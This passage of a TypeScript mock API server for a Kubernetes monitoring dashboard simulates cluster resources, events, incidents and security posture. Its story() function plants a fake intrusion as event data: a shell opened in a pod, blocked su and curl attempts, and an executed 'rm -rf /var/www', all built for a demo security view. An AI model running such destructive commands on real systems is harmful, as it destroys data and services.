// docs/api.md 의 모든 엔드포인트를 목 클러스터 위에서 구현한다.
import { LENS_KINDS } from "../src/lib/lens.ts";
import { ACCESS_BINDER, ACCESS_DIR, ACCESS_ME, graphObjects, ADDON_KINDS, accessRequests, CATALOG_KINDS, addonObjects } from "./access.ts";
import type {
  Change,
  ChangesResponse,
  EventsResponse,
  GraphResponse,
  Incident,
  IncidentEvidence,
  IncidentFinding,
  IncidentMember,
  IncidentWarning,
  IncidentsResponse,
  IntegrationList,
  Kind,
  KubeEvent,
  Meta,
  NamespacesResponse,
  Resource,
  ResourceRef,
  ResourceDetailResponse,
  ResourcesResponse,
  RuntimeJudgement,
  Status,
  TimelineResponse,
  UsageResponse,
} from "../src/api/types";
import type { MockResource, Obs, World } from "./world.ts";
import { buildChannels, buildProposals, buildQuestions, buildTerminalAudit } from "./channels.ts";
import { buildFixes } from "./fixes.ts";
import { phaseFinder } from "./phase.ts";
import { POLICIES, selects, policyChanges, policyImpact, reachCheck, reachMap, reachMatrix, reachPreview, reachTest, manifestHints, type MockWorkload } from "./reach.ts";
import { pathsOf } from "./paths.ts";
import { buildRollouts, buildStory } from "./story.ts";
import { summaryOf, tightestQuota } from "./summary.ts";

export class MockHttpError extends Error {
  constructor(
    readonly status: number,
    readonly code: string,
    message: string,
  ) {
    super(message);
  }
}

const RANK: Record<Status, number> = { error: 0, degraded: 1, pending: 2, terminating: 3, healthy: 4, unknown: 5 };
const KINDS: Kind[] = [
  "Pod", "Deployment", "ReplicaSet", "StatefulSet", "DaemonSet", "Job", "CronJob", "Service",
  "Endpoints", "EndpointSlice", "Ingress", "ConfigMap", "PersistentVolumeClaim", "PersistentVolume", "Node", "Namespace", "Application",
  "HorizontalPodAutoscaler", "Gateway", "HTTPRoute", "ServiceAccount",
  "PodDisruptionBudget", "ResourceQuota", "LimitRange", "PriorityClass", "StorageClass", "VolumeAttachment",
  "IngressClass", "GatewayClass", "GRPCRoute", "Cluster", "InferenceService", "Certificate", "Workflow",
  ...LENS_KINDS,
];
const BAD = new Set<Status>(["error", "degraded", "pending"]);

const iso = (ms: number) => new Date(Math.floor(ms / 1000) * 1000).toISOString().replace(".000Z", "Z");

function badRequest(message: string): never {
  throw new MockHttpError(400, "bad_request", message);
}

function parseTimeParam(q: URLSearchParams, key: string): number | null {
  const raw = q.get(key);
  if (!raw) return null;
  const ms = Date.parse(raw);
  if (!Number.isFinite(ms)) badRequest(`${key} 은(는) RFC 3339 시각이어야 합니다: ${raw}`);
  return ms;
}

function parseLimit(q: URLSearchParams): number {
  const raw = q.get("limit");
  if (!raw) return 100;
  const n = Number(raw);
  if (!Number.isInteger(n) || n < 1) badRequest(`limit 은 1 이상의 정수여야 합니다: ${raw}`);
  return Math.min(n, 500);
}

function parseCursor(q: URLSearchParams): number {
  const raw = q.get("cursor");
  if (!raw) return 0;
  const n = Number(raw.replace(/^o:/, ""));
  if (!raw.startsWith("o:") || !Number.isInteger(n) || n < 0) badRequest(`잘못된 cursor: ${raw}`);
  return n;
}

function page<T>(all: T[], q: URLSearchParams): { items: T[]; nextCursor: string | null } {
  const limit = parseLimit(q);
  const offset = parseCursor(q);
  const items = all.slice(offset, offset + limit);
  return { items, nextCursor: offset + limit < all.length ? `o:${offset + limit}` : null };
}

function csv(q: URLSearchParams, key: string): Set<string> | null {
  const raw = q.get(key);
  return raw ? new Set(raw.split(",").filter(Boolean)) : null;
}

function nsMatcher(q: URLSearchParams): (ns: string) => boolean {
  const ns = q.get("namespace");
  if (!ns) return () => true;
  if (ns === "_cluster") return (v) => v === "";
  return (v) => v === ns;
}

/** t 시점의 마지막 관측. 아직 없으면 null. */
function obsAt(res: MockResource, t: number): Obs | null {
  let found: Obs | null = null;
  for (const o of res.obs) {
    if (o.t > t) break;
    found = o;
  }
  return found;
}

function alive(res: MockResource, t: number): Obs | null {
  const o = obsAt(res, t);
  return o && o.change !== "Deleted" ? o : null;
}

/**
 * 목의 Pod 상세는 짧은 꼴(containers 에 상태까지)로 적어 두었다. 실제 에이전트가 보내는 꼴(spec·status·meta)로 바꿔 내보낸다.
 * 메모리 한도는 OOM 이 나는 앱만 낮게 잡는다.
 */
function realPodDetail(res: MockResource): unknown {
  const d = (res.detail ?? {}) as Record<string, unknown>;
  if (!Array.isArray(d.containers)) return res.detail;
  const flat = d.containers as Array<Record<string, unknown>>;
  const hash = res.ref.name.split("-").at(-2) ?? "";
  const statuses = flat.map((c) => ({
    name: c.name,
    image: c.image,
    ready: c.ready === true,
    restartCount: c.restartCount ?? 0,
    state: c.state === "running" ? { running: { startedAt: "2026-12-22T09:00:00Z" } } : c.state === "waiting" ? { waiting: { reason: c.reason ?? "ContainerCreating" } } : { terminated: { reason: c.reason ?? "Completed" } },
    ...(c.lastState ? { lastState: c.lastState } : {}),
  }));
  const allReady = flat.every((c) => c.ready === true);
  const scheduled = d.nodeName !== null && d.nodeName !== undefined;
  const given = Array.isArray(d.conditions) ? (d.conditions as Array<Record<string, unknown>>) : [];
  const conditions = given.length > 0 ? given : [
    { type: "PodScheduled", status: scheduled ? "True" : "False" },
    { type: "Initialized", status: "True" },
    { type: "ContainersReady", status: allReady ? "True" : "False", ...(allReady ? {} : { reason: "ContainersNotReady" }) },
    { type: "Ready", status: allReady ? "True" : "False", ...(allReady ? {} : { reason: "ContainersNotReady" }) },
  ];
  return {
    meta: { labels: { app: res.app ?? res.ref.name, ...(hash ? { "pod-template-hash": hash } : {}) }, annotations: {} },
    spec: {
      nodeName: d.nodeName ?? undefined,
      serviceAccountName: "default",
      schedulerName: "default-scheduler",
      containers: flat.map((c) => ({
        name: c.name,
        image: c.image,
        imagePullPolicy: "IfNotPresent",
        ports: [{ name: "http", containerPort: 8080, protocol: "TCP" }],
        readinessProbe: { httpGet: { path: "/ready", port: "http" }, periodSeconds: 10, failureThreshold: 3 },
        resources: { requests: { cpu: "100m", memory: "128Mi" }, limits: { cpu: "500m", memory: "256Mi" } },
      })),
    },
    status: { phase: d.phase, podIP: d.podIP ?? undefined, qosClass: d.qosClass, conditions, containerStatuses: statuses },
  };
}

function toResource(w: World, res: MockResource, o: Obs, t: number): Resource {
  const owner = res.ownerUid ? w.resources.get(res.ownerUid) : undefined;
  return {
    ...res.ref,
    status: o.status,
    reason: o.reason,
    observedAt: iso(o.t),
    firstSeenAt: iso(res.obs[0]?.t ?? o.t),
    owner: owner ? owner.ref : null,
    summary: summaryOf(w, res, o, t),
  };
}

function compareResources(a: Resource, b: Resource): number {
  return RANK[a.status] - RANK[b.status] || a.kind.localeCompare(b.kind) || a.name.localeCompare(b.name) || a.namespace.localeCompare(b.namespace);
}

export function createHandlers(w: World, clock: () => number = Date.now) {
  function resolveAt(q: URLSearchParams): number {
    const now = clock();
    const at = parseTimeParam(q, "at");
    return at === null ? now : Math.min(at, now);
  }

  /** 소유 사슬의 맨 위. 자신이 맨 위면 없다 */
  function rootOf(uid: string): { root?: ResourceRef } {
    let cur = w.resources.get(uid);
    for (let i = 0; i < 8 && cur?.ownerUid; i += 1) cur = w.resources.get(cur.ownerUid) ?? cur;
    return cur && cur.ref.uid !== uid ? { root: cur.ref } : {};
  }

  /** 문제가 있는 Pod 의 워크로드(셋까지)마다, 재연과 같이 그 네임스페이스의 첫 ConfigMap 을 문제 3분 전에 바꿨다고 본다 */
  function changedConfigs(items: Resource[]) {
    const affected = items
      .filter((r) => r.kind === "Pod" && ["error", "degraded", "pending"].includes(r.status))
      .slice(0, 3)
      .map((r) => ({ root: rootOf(r.uid).root ?? { uid: r.uid, kind: r.kind, namespace: r.namespace, name: r.name }, status: r.status, pods: 1, since: r.observedAt }));
    return affected.flatMap((a) => {
      const config = w.list.find((r) => r.ref.kind === "ConfigMap" && r.ref.namespace === a.root.namespace);
      if (!config) return [];
      const at = Date.parse(a.since) - 3 * 60_000;
      return [{ resource: config.ref, at: new Date(at).toISOString(), keys: ["application.yaml"], keysMore: false, keysHidden: true, affected: [a] }];
    });
  }

  function materializeEvent(e: World["events"][number], until: number): (KubeEvent & { tsMs: number }) | null {
    let count = 0;
    for (const t of e.occurrences) {
      if (t > until) break;
      count += 1;
    }
    if (count === 0) return null;
    const first = e.occurrences[0] as number;
    const last = e.occurrences[count - 1] as number;
    return {
      id: e.id,
      ts: iso(last),
      firstTs: iso(first),
      count,
      severity: e.severity,
      reason: e.reason,
      message: e.message,
      component: e.component,
      object: e.object,
      tsMs: last,
    };
  }

  function listEvents(filter: (e: World["events"][number]) => boolean, from: number | null, to: number | null): KubeEvent[] {
    const now = clock();
    const until = to === null ? now : Math.min(to, now);
    const out: Array<KubeEvent & { tsMs: number }> = [];
    for (const e of w.events) {
      if (!filter(e)) continue;
      const m = materializeEvent(e, until);
      if (!m) continue;
      if (from !== null && m.tsMs < from) continue;
      out.push(m);
    }
    out.sort((a, b) => b.tsMs - a.tsMs || (a.id < b.id ? 1 : -1));
    return out.map((e) => ({
      id: e.id,
      ts: e.ts,
      firstTs: e.firstTs,
      count: e.count,
      severity: e.severity,
      reason: e.reason,
      message: e.message,
      component: e.component,
      object: e.object,
    }));
  }

  // 보안 화면을 볼 수 있게: 네임스페이스마다 정책이 있거나 없고, 몇몇 Pod 는 권한이 넓다.
  function security(q: URLSearchParams) {
    const at = resolveAt(q);
    const top = (uid: string): ResourceRef | null => {
      let cur = w.resources.get(uid);
      let up: ResourceRef | null = null;
      while (cur?.ownerUid) {
        cur = w.resources.get(cur.ownerUid);
        if (cur) up = cur.ref;
      }
      return up;
    };
    const covered = new Set(["shop", "payments"]);
    const egress = new Set(["payments"]);
    const system = new Set(["kube-system", "longhorn-system", "monitoring"]);
    const policies = POLICIES.map((p) => ({ ...p, pods: [] as string[] }));
    const pods = [];
    for (const res of w.list) {
      if (res.ref.kind !== "Pod" || !alive(res, at)) continue;
      const ns = res.ref.namespace;
      const owner = top(res.ref.uid) ?? res.ref;
      const pol = policies.filter((p) => selects(p, owner));
      for (const p of pol) p.pods.push(res.ref.uid);
      const name = res.ref.name;
      const findings: { code: string; severity: "high" | "low"; containers: string[] }[] = [];
      if (system.has(ns) && /node|exporter|cilium|longhorn|csi/.test(name)) findings.push({ code: "hostPath", severity: "high", containers: [] }, { code: "hostNetwork", severity: "high", containers: [] });
      if (/exporter/.test(name)) findings.push({ code: "hostPID", severity: "high", containers: [] });
      if (!covered.has(ns)) findings.push({ code: "mayRunAsRoot", severity: "low", containers: [name.split("-")[0] ?? name] }, { code: "noSeccomp", severity: "low", containers: [name.split("-")[0] ?? name] });
      pods.push({
        pod: res.ref,
        owner: top(res.ref.uid),
        ingress: pol.length > 0 ? "covered" : system.has(ns) ? "exempt" : "none",
        egress: egress.has(ns) ? "covered" : system.has(ns) ? "exempt" : "none",
        policies: pol.map(({ uid, kind, namespace, name: n }) => ({ uid, kind, namespace, name: n })),
        findings,
        settings: true,
        partial: false,
        // 백엔드처럼: DaemonSet 은 노드 에이전트, csi 컨테이너는 저장소 드라이버, kube-system 은 시스템
        role: top(res.ref.uid)?.kind === "DaemonSet" ? ("node" as const) : /csi/.test(name) ? ("storage" as const) : ns === "kube-system" ? ("system" as const) : undefined,
      });
    }
    const host = pods.filter((p) => p.findings.some((f) => f.code === "hostNetwork"));
    return {
      at: iso(at),
      collected: { networkPolicies: true, podSettings: true, reports: true },
      pods,
      namespaces: [...new Set(pods.map((p) => p.pod.namespace))].sort().map((name) => ({ name, enforce: name === "kube-system" ? "privileged" : ["shop", "payments"].includes(name) ? "baseline" : "", warn: "", audit: "" })),
      policies: policies.filter((p) => !q.get("namespace") || p.namespace === q.get("namespace")),
      admission: [
        { uid: "kp-1", kind: "ClusterPolicy", namespace: "", name: "disallow-privileged", actions: ["Deny"], resources: ["Pod"] },
        { uid: "kp-2", kind: "ClusterPolicy", namespace: "", name: "disallow-host-namespaces", actions: ["Audit"], resources: ["Pod"] },
      ],
      results: [
        { policy: "disallow-privileged", counts: { pass: pods.length } },
        { policy: "disallow-host-namespaces", counts: { pass: pods.length - host.length, fail: host.length } },
      ],
      resultsOmitted: 0,
      violations: host.map((p) => ({ policy: "disallow-host-namespaces", rule: "host-namespaces", result: "fail", severity: "medium", resource: p.pod, exists: true, owner: p.owner })),
    };
  }

  const topUid = (uid: string): string => {
    const up = w.resources.get(uid)?.ownerUid;
    return up ? topUid(up) : uid;
  };

  /** 실행 중인 Pod 를 가장 위 소유자로 묶는다 */
  function reachWorkloads(at: number): MockWorkload[] {
    const out = new Map<string, MockWorkload>();
    for (const res of w.list) {
      if (res.ref.kind !== "Pod" || !alive(res, at)) continue;
      let cur = res;
      for (let up = cur.ownerUid ? w.resources.get(cur.ownerUid) : undefined; up; up = up.ownerUid ? w.resources.get(up.ownerUid) : undefined) cur = up;
      const found = out.get(cur.ref.uid);
      if (found) found.pods += 1;
      else out.set(cur.ref.uid, { target: cur.ref, pods: 1 });
    }
    return [...out.values()].sort((a, b) => a.target.namespace.localeCompare(b.target.namespace) || a.target.name.localeCompare(b.target.name));
  }

  function meta(): Meta {
    const namespaces = [...new Set(w.list.map((r) => r.ref.namespace).filter((ns) => ns !== ""))].sort();
    return { clusterId: w.clusterId, oldest: iso(w.oldest), newest: iso(clock()), retentionDays: 14, kinds: KINDS, namespaces, usageMaxMinutes: 10080, nodeHistory: true };
  }

  function namespaces(q: URLSearchParams): NamespacesResponse {
    const at = resolveAt(q);
    const map = new Map<string, NamespacesResponse["items"][number]>();
    for (const res of w.list) {
      const o = alive(res, at);
      if (!o) continue;
      let item = map.get(res.ref.namespace);
      if (!item) {
        item = {
          namespace: res.ref.namespace,
          total: 0,
          byStatus: { healthy: 0, degraded: 0, error: 0, pending: 0, terminating: 0, unknown: 0 },
          worst: "unknown",
          warnings: 0,
        };
        map.set(res.ref.namespace, item);
      }
      item.total += 1;
      item.byStatus[o.status] += 1;
      if (RANK[o.status] < RANK[item.worst]) item.worst = o.status;
    }
    for (const e of w.events) {
      if (e.severity !== "WARN") continue;
      const m = materializeEvent(e, at);
      if (!m || m.tsMs < at - 3_600_000) continue;
      const item = map.get(e.object.namespace);
      if (item) item.warnings += 1;
    }
    return { at: iso(at), items: [...map.values()].sort((a, b) => a.namespace.localeCompare(b.namespace)) };
  }

  function resources(q: URLSearchParams): ResourcesResponse {
    const at = resolveAt(q);
    const inNs = nsMatcher(q);
    const kinds = csv(q, "kind");
    const statuses = csv(q, "status");
    const needle = (q.get("q") ?? "").toLowerCase();
    const all: Resource[] = [];
    for (const res of w.list) {
      if (!inNs(res.ref.namespace)) continue;
      if (kinds && !kinds.has(res.ref.kind)) continue;
      if (needle && !res.ref.name.toLowerCase().includes(needle)) continue;
      const o = alive(res, at);
      if (!o) continue;
      if (statuses && !statuses.has(o.status)) continue;
      all.push(toResource(w, res, o, at));
    }
    all.sort(compareResources);
    const out: ResourcesResponse = { at: iso(at), ...page(all, q), total: all.length };
    if (q.get("ancestors") === "1") {
      const listed = new Set(out.items.map((r) => r.uid));
      out.ancestors = {};
      for (const { owner } of out.items) if (owner && !listed.has(owner.uid)) out.ancestors[owner.uid] ??= resource(owner.uid, new URLSearchParams({ at: iso(at) })).owners;
    }
    return out;
  }

  /** 종류마다의 수와 문제 수 */
  function resourceCounts(q: URLSearchParams) {
    const items: Record<string, { total: number; problems: number }> = {};
    for (const k of csv(q, "kind") ?? []) items[k] = { total: 0, problems: 0 };
    const all = new URLSearchParams([...q, ["limit", "5000"]]);
    for (const r of resources(all).items) {
      const c = (items[r.kind] ??= { total: 0, problems: 0 });
      c.total += 1;
      if (["error", "degraded", "pending"].includes(r.status)) c.problems += 1;
    }
    return { at: iso(resolveAt(q)), items };
  }

  function resource(uid: string, q: URLSearchParams): ResourceDetailResponse {
    const at = resolveAt(q);
    const res = w.resources.get(uid);
    const o = res ? obsAt(res, at) : null;
    if (!res || !o) throw new MockHttpError(404, "not_found", `리소스를 찾을 수 없습니다: ${uid}`);

    const owners: Resource[] = [];
    let cur = res.ownerUid ? w.resources.get(res.ownerUid) : undefined;
    while (cur) {
      const co = obsAt(cur, at);
      if (co) owners.push(toResource(w, cur, co, at));
      cur = cur.ownerUid ? w.resources.get(cur.ownerUid) : undefined;
    }

    const children: Resource[] = [];
    for (const cuid of w.children.get(uid) ?? []) {
      const c = w.resources.get(cuid);
      const co = c ? alive(c, at) : null;
      if (c && co) children.push(toResource(w, c, co, at));
    }
    children.sort(compareResources);

    const related: ResourceDetailResponse["related"] = [];
    for (const e of w.edges) {
      const otherUid = e.source === uid ? e.target : e.target === uid ? e.source : null;
      if (!otherUid) continue;
      const other = w.resources.get(otherUid);
      const oo = other ? alive(other, at) : null;
      if (other && oo) related.push({ type: e.type, direction: e.source === uid ? "out" : "in", resource: toResource(w, other, oo, at) });
    }
    related.sort((a, b) => a.type.localeCompare(b.type) || compareResources(a.resource, b.resource));

    const history = res.obs
      .filter((h) => h.t <= at)
      .reverse()
      .slice(0, 200)
      .map((h) => ({ observedAt: iso(h.t), change: h.change, status: h.status, reason: h.reason }));

    return {
      at: iso(at),
      resource: {
        ...toResource(w, res, o, at),
        resourceVersion: String(100_000 + res.obs.filter((h) => h.t <= at).length * 37 + (uid.charCodeAt(0) % 50)),
        deleted: o.change === "Deleted",
        truncated: false,
        detail: res.ref.kind === "Pod" ? realPodDetail(res) : res.detail,
      },
      owners,
      children: children.slice(0, 200),
      related,
      history,
      events: listEvents((e) => e.object.uid === uid, null, at).slice(0, 100),
    };
  }

  function graph(q: URLSearchParams): GraphResponse {
    const at = resolveAt(q);
    const inNs = nsMatcher(q);
    const scoped = q.get("namespace") !== null && q.get("namespace") !== "";
    const kinds = csv(q, "kind");
    const statuses = csv(q, "status");

    const state = new Map<string, Obs>();
    for (const res of w.list) {
      const o = alive(res, at);
      if (o) state.set(res.ref.uid, o);
    }

    const include = new Set<string>();
    for (const res of w.list) {
      if (!state.has(res.ref.uid) || !inNs(res.ref.namespace)) continue;
      if (kinds && !kinds.has(res.ref.kind)) continue;
      include.add(res.ref.uid);
    }
    if (statuses) {
      const keep = new Set<string>();
      for (const uid of include) {
        const o = state.get(uid);
        if (!o || !statuses.has(o.status)) continue;
        keep.add(uid);
        // 소유 사슬(조상)
        let owner = w.resources.get(uid)?.ownerUid ?? null;
        while (owner && state.has(owner)) {
          keep.add(owner);
          owner = w.resources.get(owner)?.ownerUid ?? null;
        }
      }
      include.clear();
      keep.forEach((u) => include.add(u));
    } else if (scoped) {
      // 네임스페이스 리소스가 가리키는 클러스터 범위 리소스(Node, PV)
      for (const e of w.edges) {
        if (include.has(e.source) && state.has(e.target) && w.resources.get(e.target)?.ref.namespace === "") include.add(e.target);
      }
    }

    const edges: GraphResponse["edges"] = [];
    for (const uid of include) {
      const owner = w.resources.get(uid)?.ownerUid;
      if (owner && include.has(owner)) edges.push({ source: owner, target: uid, type: "owns" });
    }
    for (const e of w.edges) {
      if (include.has(e.source) && include.has(e.target)) edges.push({ source: e.source, target: e.target, type: e.type });
    }

    const nodes: GraphResponse["nodes"] = [];
    for (const res of w.list) {
      const o = state.get(res.ref.uid);
      if (!o || !include.has(res.ref.uid)) continue;
      const quota = res.ref.kind === "ResourceQuota" ? tightestQuota(res.detail) : null;
      nodes.push({ ...res.ref, status: o.status, reason: o.reason, ...(quota ? { quota } : {}) });
    }
    const truncated = nodes.length > 2000;
    return { at: iso(at), nodes: truncated ? nodes.slice(0, 2000) : nodes, edges, truncated };
  }

  function events(q: URLSearchParams): EventsResponse {
    const inNs = nsMatcher(q);
    const uid = q.get("uid");
    const severity = q.get("severity");
    if (severity && severity !== "INFO" && severity !== "WARN") badRequest(`severity 는 INFO 또는 WARN 이어야 합니다: ${severity}`);
    const reason = q.get("reason");
    const needle = (q.get("q") ?? "").toLowerCase();
    const all = listEvents(
      (e) =>
        inNs(e.object.namespace) &&
        (!uid || e.object.uid === uid) &&
        (!severity || e.severity === severity) &&
        (!reason || e.reason === reason) &&
        (!needle || e.message.toLowerCase().includes(needle)),
      parseTimeParam(q, "from"),
      parseTimeParam(q, "to"),
    );
    return page(all.map((e) => ({ ...e, ...rootOf(e.object.uid) })), q);
  }

  function changes(q: URLSearchParams): ChangesResponse {
    const now = clock();
    const inNs = nsMatcher(q);
    const uid = q.get("uid");
    const kinds = csv(q, "kind");
    const from = parseTimeParam(q, "from");
    const to = Math.min(parseTimeParam(q, "to") ?? now, now);
    const onlyStatus = q.get("onlyStatus") === "true";
    const phaseOf = phaseFinder(w, now);
    const all: Change[] = [];
    for (const c of w.changes) {
      if (c.t > to) continue;
      if (from !== null && c.t < from) break;
      if (uid && c.uid !== uid) continue;
      const res = w.resources.get(c.uid);
      if (!res || !inNs(res.ref.namespace)) continue;
      if (kinds && !kinds.has(res.ref.kind)) continue;
      if (onlyStatus && c.change === "Updated" && c.status === c.prevStatus) continue;
      const phase = phaseOf(c);
      all.push({ id: c.id, observedAt: iso(c.t), change: c.change, resource: res.ref, status: c.status, reason: c.reason, prevStatus: c.prevStatus, ...rootOf(c.uid), ...(phase ? { transient: true, phase } : {}) });
    }
    return page(all, q);
  }

  function timeline(q: URLSearchParams): TimelineResponse {
    const now = clock();
    const inNs = nsMatcher(q);
    const to = parseTimeParam(q, "to") ?? now;
    const from = parseTimeParam(q, "from") ?? to - 3_600_000;
    if (from >= to) badRequest("from 은 to 보다 앞서야 합니다");
    const rawBuckets = q.get("buckets");
    const n = rawBuckets ? Number(rawBuckets) : 120;
    if (!Number.isInteger(n) || n < 1) badRequest(`buckets 는 1 이상의 정수여야 합니다: ${rawBuckets}`);
    const count = Math.min(n, 300);
    const bucketSeconds = Math.max(1, Math.ceil((to - from) / 1000 / count));
    const buckets = Array.from({ length: count }, (_, i) => ({ t: iso(from + i * bucketSeconds * 1000), warnings: 0, events: 0, changes: 0, bad: 0 }));
    const index = (t: number) => Math.floor((t - from) / (bucketSeconds * 1000));
    const visibleUntil = Math.min(to, now);

    for (const e of w.events) {
      if (!inNs(e.object.namespace)) continue;
      for (const t of e.occurrences) {
        if (t > visibleUntil) break;
        if (t < from) continue;
        const b = buckets[index(t)];
        if (!b) continue;
        b.events += 1;
        if (e.severity === "WARN") b.warnings += 1;
      }
    }
    const phaseOf = phaseFinder(w, now);
    for (const c of w.changes) {
      if (c.t > visibleUntil) continue;
      if (c.t < from) break;
      const res = w.resources.get(c.uid);
      if (!res || !inNs(res.ref.namespace)) continue;
      const b = buckets[index(c.t)];
      if (!b) continue;
      b.changes += 1;
      if (BAD.has(c.status) && c.status !== c.prevStatus && c.change !== "Deleted" && phaseOf(c) === null) b.bad += 1;
    }
    return { from: iso(from), to: iso(to), bucketSeconds, buckets };
  }

  const HOUR = 3_600_000;
  function span(q: URLSearchParams, fallbackMs: number): { from: number; to: number } {
    const now = clock();
    const to = Math.min(parseTimeParam(q, "to") ?? now, now);
    const from = parseTimeParam(q, "from") ?? to - fallbackMs;
    if (from >= to) badRequest("from 은 to 보다 앞이어야 합니다");
    return { from: Math.max(from, to - 24 * HOUR), to };
  }

  function rollouts(q: URLSearchParams) {
    const { from, to } = span(q, 6 * HOUR);
    return buildRollouts(w, nsMatcher(q), from, to, clock());
  }

  // 목에만 있는 보안 사건: shop/storefront 의 파드 하나에 누가 터미널로 들어와 권한 상승과 삭제를 시도하고, 20분 전에 격리됐다.
  // 재연의 보안 장면(/replay 에서 storefront)과 격리 목록이 이것을 보여 준다.
  const JAIL_LABEL = "security.example.io/quarantine";
  function incident() {
    const pod = w.list.find((r) => r.ref.kind === "Pod" && r.ref.namespace === "shop" && r.ref.name.startsWith("storefront-"));
    return pod ? { pod: pod.ref, at: Math.floor(clock() / 1000) * 1000 - 20 * 60_000 } : null;
  }

  function story(uid: string, q: URLSearchParams) {
    const { from, to } = span(q, HOUR);
    const out = buildStory(w, uid, from, to);
    if (!out) throw new MockHttpError(404, "not_found", "없는 리소스다");
    const hit = incident();
    if (hit && out.workload.namespace === "shop" && out.workload.name === "storefront" && hit.at - 120_000 >= from && hit.at <= to) {
      const at = (s: number) => new Date(hit.at + s * 1000).toISOString();
      const sec = (s: number, reason: string, message: string, extra: object = {}) => ({ at: at(s), type: "security" as const, source: "tetragon", object: hit.pod, reason, message, ...extra });
      out.steps = [
        ...out.steps,
        sec(-71, "EXEC", '/usr/bin/sh -c "echo; TERM=xterm-256color; exec bash"', { parent: "/usr/bin/containerd-shim-runc-v2", userId: 10001 }),
        sec(-70, "EXEC", "/usr/bin/bash", { parent: "/usr/bin/sh" }),
        sec(-58, "EXEC", "/usr/bin/id", { parent: "/usr/bin/bash" }),
        sec(-50, "SIGKILL", "/usr/bin/bash", { target: "/usr/bin/su", hook: "security_bprm_creds_for_exec", policies: ["privesc-block"], count: 12, until: at(-30) }),
        sec(-41, "SIGKILL", "/usr/bin/bash", { target: "/usr/bin/curl", hook: "security_bprm_creds_for_exec", policies: ["runtime-guard-recon-block"] }),
        sec(-25, "EXEC", "/usr/bin/rm -rf /var/www", { parent: "/usr/bin/bash" }),
        { at: at(0), type: "event" as const, source: "responder (격리 라벨)", object: hit.pod, reason: "Quarantined", message: "보안 탐지로 격리됨 (RuntimeCompromiseBlocked). 원래 라벨을 떼어 서비스에서 뺐습니다.", severity: "WARN" as const },
      ].sort((a, b) => a.at.localeCompare(b.at)) as typeof out.steps;
    }
    return out;
  }

  function quarantine(q: URLSearchParams) {
    const hit = incident();
    const now = clock();
    const ns = q.get("namespace");
    const items = hit && (!ns || ns === hit.pod.namespace)
      ? [{ pod: hit.pod, workload: null, app: "storefront", reason: "터미널 접속 뒤 권한 상승 시도 (RuntimeCompromiseBlocked)", quarantinedAt: new Date(hit.at).toISOString(), state: "held", stateAt: new Date(now).toISOString(), phase: "Running", node: "worker-1" }]
      : [];
    return { items, label: JAIL_LABEL, annotations: { reason: "security.example.io/reason", quarantinedAt: "security.example.io/quarantined-at", originalLabels: "security.example.io/original-labels" },
      from: new Date(now - 7 * 24 * HOUR).toISOString(), to: new Date(now).toISOString() };
  }

  // 장애: 구간 안에서 error·degraded 였던 Pod 를 워크로드(소유 사슬의 맨 위)별로 묶는다.
  // 실제 판정(internal/backend/incident)보다 단순하다: 최소 시간 없이 상태가 나빴던 구간을 그대로 쓴다.
  const SEVERE = new Set(["CrashLoopBackOff", "OOMKilled", "ImagePullBackOff", "ErrImagePull", "Error", "CreateContainerConfigError"]);
  const REASON_FINDING: Record<string, IncidentFinding["code"]> = {
    CrashLoopBackOff: "crash",
    Error: "exit",
    OOMKilled: "oom",
    ImagePullBackOff: "image",
    ErrImagePull: "image",
    Unschedulable: "scheduling",
    ProvisioningFailed: "volume",
    CreateContainerConfigError: "config",
  };

  function podSpans(res: MockResource, from: number, to: number): IncidentMember[] {
    const out: IncidentMember[] = [];
    let open: Obs | null = null;
    const reasons = new Set<string>();
    const close = (end: number | null) => {
      if (!open) return;
      if ((end ?? to) >= from) {
        const rs = [...reasons];
        out.push({ resource: res.ref, start: iso(open.t), end: end === null ? null : iso(end), reasons: rs, restarts: rs.includes("CrashLoopBackOff") ? 6 : rs.includes("OOMKilled") ? 3 : 0, oomKills: rs.includes("OOMKilled") ? 3 : 0 });
      }
      open = null;
      reasons.clear();
    };
    for (const o of res.obs) {
      if (o.t > to) break;
      const bad = o.change !== "Deleted" && (o.status === "error" || o.status === "degraded" || (o.status === "pending" && o.reason === "Unschedulable"));
      if (bad) {
        open ??= o;
        if (o.reason) reasons.add(o.reason);
      } else close(o.t);
    }
    close(null);
    // 같은 파드가 여러 번 나빴던 것은 한 줄로 (실제 응답도 파드마다 하나다)
    const [first, ...rest] = out;
    if (!first) return out;
    return [rest.reduce((a, m) => ({ ...a, end: m.end, reasons: [...new Set([...a.reasons, ...m.reasons])], restarts: Math.max(a.restarts, m.restarts), oomKills: Math.max(a.oomKills, m.oomKills) }), first)];
  }

  function podWarnings(pods: Set<string>, from: number, to: number): IncidentWarning[] {
    return listEvents((e) => pods.has(e.object.uid) && e.severity !== "INFO", from, to)
      .slice(0, 3)
      .map((e) => ({ resource: e.object, reason: e.reason, message: e.message, count: e.count, last: e.ts }));
  }

  function incidentList(q: URLSearchParams): IncidentsResponse {
    const { from, to } = span(q, 24 * HOUR);
    const match = nsMatcher(q);
    const groups = new Map<string, { root: ResourceRef; members: IncidentMember[] }>();
    for (const r of w.list) {
      if (r.ref.kind !== "Pod" || !match(r.ref.namespace)) continue;
      for (const m of podSpans(r, from, to)) {
        const root = rootOf(r.ref.uid).root ?? r.ref;
        const g = groups.get(root.uid) ?? { root, members: [] };
        g.members.push(m);
        groups.set(root.uid, g);
      }
    }
    const items: Incident[] = [...groups.values()].map(({ root, members }) => {
      const start = members.map((m) => m.start).sort()[0] ?? iso(from);
      const ends = members.map((m) => m.end);
      const end = ends.includes(null) ? null : (ends as string[]).sort().at(-1) ?? null;
      const count = new Map<string, number>();
      for (const m of members) for (const r of m.reasons) count.set(r, (count.get(r) ?? 0) + 1);
      const reasons = [...count].map(([reason, resources]) => ({ reason, resources })).sort((a, b) => Number(SEVERE.has(b.reason)) - Number(SEVERE.has(a.reason)) || b.resources - a.resources);
      return {
        id: `${root.uid}@${start}`,
        root,
        start,
        end,
        severe: reasons.some((r) => SEVERE.has(r.reason)),
        reasons,
        restarts: members.reduce((a, m) => a + m.restarts, 0),
        oomKills: members.reduce((a, m) => a + m.oomKills, 0),
        members,
        memberCount: members.length,
        warnings: podWarnings(new Set(members.map((m) => m.resource.uid)), Date.parse(start) - 10 * 60_000, end ? Date.parse(end) : to),
      };
    });
    items.sort((a, b) => b.start.localeCompare(a.start));
    return { from: iso(from), to: iso(to), items, more: false };
  }

  function incidentEvidence(q: URLSearchParams): IncidentEvidence {
    const rootUid = q.get("root") ?? badRequest("root 가 필요합니다");
    const start = parseTimeParam(q, "start") ?? badRequest("start 가 필요합니다");
    const end = parseTimeParam(q, "end") ?? clock();
